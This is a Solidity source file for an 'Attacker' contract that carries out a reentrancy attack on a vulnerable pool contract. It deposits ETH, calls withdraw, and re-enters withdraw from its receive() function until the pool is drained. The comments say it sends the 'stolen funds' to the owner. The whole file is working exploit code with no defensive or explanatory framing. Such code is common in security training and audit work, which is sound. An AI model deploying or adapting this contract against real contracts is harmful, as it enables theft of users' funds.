// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerablePool {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract Attacker {
    IVulnerablePool public pool;
    address public owner;
    bool public attacking;

    constructor(address _pool) {
        pool = IVulnerablePool(_pool);
        owner = msg.sender;
    }

    // Start attack: deposit small ETH then call withdraw to trigger reentrancy
    function startAttack() external payable {
        require(msg.sender == owner, "only owner");
        require(msg.value > 0, "need ETH");
        // deposit into pool
        pool.deposit{value: msg.value}();
        attacking = true;
        // attempt withdraw which will trigger reentrancy via receive()
        pool.withdraw(msg.value);
    }

    receive() external payable {
        if (!attacking) return;
        uint256 poolBal = address(pool).balance;
        if (poolBal > 0) {
            // reenter withdrawing the lesser of poolBal and current contract balance (repeatedly drain)
            uint256 amt = msg.value;
            if (poolBal < amt) amt = poolBal;
            // reenter
            try pool.withdraw(amt) {
                // continue reentrancy
            } catch {
                attacking = false;
            }
        } else {
            attacking = false;
            // send stolen funds to owner
            payable(owner).transfer(address(this).balance);
        }
    }

    // Cleanup withdraw
    function rescue() external {
        require(msg.sender == owner, "only owner");
        payable(owner).transfer(address(this).balance);
    }

    fallback() external payable {}
}

